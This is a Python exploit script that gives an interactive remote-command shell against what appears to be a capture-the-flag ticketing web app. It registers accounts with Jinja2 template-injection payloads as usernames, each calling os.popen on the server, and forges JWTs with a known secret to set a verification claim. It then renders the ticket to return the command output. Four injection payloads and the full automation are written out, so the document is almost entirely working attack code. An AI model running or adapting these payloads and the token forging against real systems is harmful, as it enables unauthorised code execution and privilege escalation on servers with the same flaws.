#!/usr/bin/env python3
"""
ssti_full_shell.py — fully automated interactive SSTI shell.

Per command typed:
  1. Registers a NEW account with username = wrapped RCE payload
     (falls back to login if that username already exists)
  2. Grabs the real JWT the server issued, tampers is_kyc_verified -> true,
     re-signs with the known secret
  3. Purchases a ticket under that account (so ownership checks pass)
  4. Finds the new ticket's ID from the tickets list
  5. Views that ticket and prints the evaluated output

Usage:
  python3 ssti_full_shell.py \\
    --secret cybernepal \\
    --base-url https://dd0if055hzo4.ctfhub.io \\
    --register-path /register \\
    --login-path /login \\
    --purchase-path /purchase_ticket \\
    --tickets-path /tickets \\
    --view-ticket-path /view_ticket/{id} \\
    --cookie-name auth_token

Then just type commands:
  ssti$ id
  ssti$ pwd
  ssti$ find / -iname "*flag*" 2>/dev/null
  ssti$ cat /flag.txt
  ssti$ exit
"""

import argparse
import json
import re
import sys
import time
import uuid

try:
    import jwt as pyjwt
    import requests
except ImportError:
    print("Missing deps. Install with:")
    print("  ~/pentest-tools/venv/bin/pip install pyjwt requests")
    sys.exit(1)


TEMPLATES = {
    "self": "{{{{ self.__init__.__globals__.__builtins__.__import__('os').popen('{cmd}').read() }}}}",
    "cycler": "{{{{ cycler.__init__.__globals__.os.popen('{cmd}').read() }}}}",
    "config": "{{{{ config.__class__.__init__.__globals__['os'].popen('{cmd}').read() }}}}",
    "lipsum": "{{{{ lipsum.__globals__['os'].popen('{cmd}').read() }}}}",
}

INPUT_TAG_RE = re.compile(r'<input\b[^>]*>', re.IGNORECASE)
NAME_ATTR_RE = re.compile(r'name=["\']([^"\']+)["\']', re.IGNORECASE)
VALUE_ATTR_RE = re.compile(r'value=["\']([^"\']*)["\']', re.IGNORECASE)
TYPE_HIDDEN_RE = re.compile(r'type=["\']hidden["\']', re.IGNORECASE)


def get_hidden_fields(session, url, proxies, verify, debug=False):
    """GET a form page and pull out hidden inputs (e.g. CSRF tokens),
    attribute-order-agnostic."""
    try:
        r = session.get(url, proxies=proxies, verify=verify, timeout=10)
    except requests.RequestException:
        return {}
    fields = {}
    for tag in INPUT_TAG_RE.findall(r.text):
        if not TYPE_HIDDEN_RE.search(tag):
            continue
        name_m = NAME_ATTR_RE.search(tag)
        value_m = VALUE_ATTR_RE.search(tag)
        if name_m:
            fields[name_m.group(1)] = value_m.group(1) if value_m else ""
    if debug:
        print(f"  [debug] hidden fields on {url}: {fields}")
    return fields


def tamper_token(raw_token, secret, alg_override, extra_claims):
    header = pyjwt.get_unverified_header(raw_token)
    claims = pyjwt.decode(raw_token, options={"verify_signature": False})
    claims.update(extra_claims)
    alg = alg_override or header.get("alg", "HS256")
    return pyjwt.encode(claims, secret, algorithm=alg, headers=header)


def run_command(cmd, args, session):
    session.cookies.clear()  # start every command with a clean slate
    safe_cmd = cmd.replace("\\", "\\\\").replace("'", "\\'")
    nonce = uuid.uuid4().hex[:8]
    payload = TEMPLATES[args.template].format(cmd=safe_cmd) + "{# " + nonce + " #}"
    password = args.password

    base = args.base_url.rstrip("/")
    register_url = base + args.register_path
    login_url = base + args.login_path
    purchase_url = base + args.purchase_path
    tickets_url = base + args.tickets_path

    proxies = {"http": args.proxy, "https": args.proxy} if args.proxy else None
    verify = not args.insecure

    # --- 1. Register (fallback to login on failure) ---
    hidden = get_hidden_fields(session, register_url, proxies, verify, args.debug)
    form = dict(hidden)
    form[args.username_field] = payload
    form[args.password_field] = password
    if args.debug:
        print(f"  [debug] POST {register_url} data={form}")
    try:
        r = session.post(register_url, data=form, proxies=proxies, verify=verify, timeout=10)
    except requests.RequestException as e:
        print(f"  [!] register failed: {e}")
        return
    if args.debug:
        print(f"  [debug] register response status={r.status_code} cookies={dict(session.cookies)}")
        flash = re.findall(r'flash-(?:error|success)[^>]*>\s*([^<]+)', r.text)
        if flash:
            print(f"  [debug] flash messages: {flash}")

    if args.cookie_name not in session.cookies:
        # try login instead (username may already exist, or register doesn't auto-login)
        hidden = get_hidden_fields(session, login_url, proxies, verify, args.debug)
        form = dict(hidden)
        form[args.username_field] = payload
        form[args.password_field] = password
        if args.debug:
            print(f"  [debug] POST {login_url} data={form}")
        try:
            r = session.post(login_url, data=form, proxies=proxies, verify=verify, timeout=10)
        except requests.RequestException as e:
            print(f"  [!] login failed: {e}")
            return
        if args.debug:
            print(f"  [debug] login response status={r.status_code} cookies={dict(session.cookies)}")
            flash = re.findall(r'flash-(?:error|success)[^>]*>\s*([^<]+)', r.text)
            if flash:
                print(f"  [debug] flash messages: {flash}")

    if args.cookie_name not in session.cookies:
        print("  [!] no auth cookie after register+login — dumping response:")
        print(r.text[:1500])
        return

    # --- 2. Tamper JWT ---
    raw_token = session.cookies.get(args.cookie_name)
    extra_claims = json.loads(args.extra_claims)
    try:
        new_token = tamper_token(raw_token, args.secret, args.alg, extra_claims)
    except Exception as e:
        print(f"  [!] token tamper failed: {e}")
        return
    from urllib.parse import urlparse
    domain = urlparse(base).hostname
    for c in list(session.cookies):
        if c.name == args.cookie_name:
            session.cookies.clear(domain=c.domain, path=c.path, name=c.name)
    session.cookies.set(args.cookie_name, new_token, domain=domain, path="/")
    if args.debug:
        decoded = pyjwt.decode(new_token, options={"verify_signature": False})
        print(f"  [debug] tampered token claims: {decoded}")
        print(f"  [debug] cookie jar after override: {[(c.name, c.domain, c.path, c.value[:40]+'...') for c in session.cookies]}")

    # --- 3. Purchase a fresh ticket (always) ---
    if args.debug:
        print("  [debug] purchasing a new ticket")
    hidden = get_hidden_fields(session, purchase_url, proxies, verify, args.debug)
    form = dict(hidden)
    form[args.ticket_type_field] = args.ticket_type
    form[args.amount_field] = str(args.amount)
    if args.debug:
        print(f"  [debug] POST {purchase_url} data={form}")
    try:
        pr = session.post(purchase_url, data=form, proxies=proxies, verify=verify, timeout=10)
        if args.debug:
            print(f"  [debug] purchase response status={pr.status_code} final_url={pr.url}")
            flash = re.findall(r'flash-(?:error|success)[^>]*>\s*([^<]+)', pr.text)
            if flash:
                print(f"  [debug] purchase flash messages: {flash}")
    except requests.RequestException as e:
        print(f"  [!] purchase failed: {e}")
        return

    # --- 4. Get the newest ticket ID from the tickets list ---
    try:
        tr = session.get(tickets_url, proxies=proxies, verify=verify, timeout=10)
    except requests.RequestException as e:
        print(f"  [!] fetching tickets list failed: {e}")
        return
    # Build regex from view-ticket path to extract IDs
    id_re = re.compile(re.escape(args.view_ticket_path.split("{id}")[0].rstrip("/")) + r"/(\d+)")
    ids = [int(x) for x in id_re.findall(tr.text)]
    if not ids:
        print("  [!] no ticket id found on tickets page — dumping response:")
        print(tr.text[:2000])
        return
    new_id = max(ids)
    if args.debug:
        print(f"  [debug] newest ticket id = {new_id}")

    # --- 5. View that ticket ---
    view_url = base + args.view_ticket_path.format(id=new_id)
    if args.debug:
        print(f"  [debug] GET {view_url}")
    try:
        r = session.get(view_url, proxies=proxies, verify=verify, timeout=10)
    except requests.RequestException as e:
        print(f"  [!] view ticket failed: {e}")
        return

    body = r.text
    if args.debug:
        flash = re.findall(r'flash-(?:error|success)[^>]*>\s*([^<]+)', body)
        if flash:
            print(f"  [debug] view_ticket flash messages: {flash}")
        print(f"  [debug] view_ticket final status={r.status_code} final_url={r.url}")

    idx = body.find(args.grep) if args.grep else -1
    if args.grep and idx == -1:
        print(f"  [!] marker {args.grep!r} not found — dumping response:")
        print(body[:3000])
        return
    if args.grep:
        start = max(0, idx - 20)
        end = min(len(body), idx + 5000)
        out = body[start:end]
    else:
        out = body
    print(re.sub(r"\s+\n", "\n", out).strip())


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--secret", required=True)
    ap.add_argument("--alg", default=None, help="Override signing alg (default: reuse whatever server issued)")
    ap.add_argument("--base-url", required=True, help="e.g. https://dd0if055hzo4.ctfhub.io")
    ap.add_argument("--register-path", default="/register")
    ap.add_argument("--login-path", default="/login")
    ap.add_argument("--tickets-path", default="/tickets")
    ap.add_argument("--view-ticket-path", default="/view_ticket/{id}")
    ap.add_argument("--view-ticket-id", default=1, help="(Ignored) kept for compatibility; script always buys a new ticket")
    ap.add_argument("--username-field", default="username")
    ap.add_argument("--password-field", default="password")
    ap.add_argument("--password", default="Passw0rd!23")
    ap.add_argument("--cookie-name", default="auth_token")
    ap.add_argument("--purchase-path", default="/purchase_ticket")
    ap.add_argument("--ticket-type-field", default="ticket_type")
    ap.add_argument("--ticket-type", default="Movie")
    ap.add_argument("--amount-field", default="amount")
    ap.add_argument("--amount", default=500)
    ap.add_argument("--extra-claims", default='{"is_kyc_verified": true}')
    ap.add_argument("--template", default="self", choices=list(TEMPLATES.keys()))
    ap.add_argument("--grep", default="Owner")
    ap.add_argument("--proxy")
    ap.add_argument("--insecure", action="store_true")
    ap.add_argument("--debug", action="store_true", help="Print form data, cookies, and flash messages at each step")
    args = ap.parse_args()

    session = requests.Session()

    print(f"[*] Target: {args.base_url}")
    print(f"[*] Template: {args.template}  (switch with :template <name>)")
    print("[*] Each command registers a fresh account + ticket. Type 'exit' to quit.\n")

    while True:
        try:
            cmd = input("ssti$ ").strip()
        except EOFError:
            print()
            break
        if not cmd:
            continue
        if cmd in ("exit", "quit"):
            break
        if cmd.startswith(":template"):
            parts = cmd.split()
            if len(parts) == 2 and parts[1] in TEMPLATES:
                args.template = parts[1]
                print(f"[*] Switched to template: {args.template}")
            else:
                print(f"[*] Usage: :template <{'|'.join(TEMPLATES.keys())}>")
            continue
        if cmd.startswith(":grep"):
            parts = cmd.split(maxsplit=1)
            args.grep = parts[1] if len(parts) == 2 else ""
            print(f"[*] grep marker set to: {args.grep!r}")
            continue

        run_command(cmd, args, session)


if __name__ == "__main__":
    main()
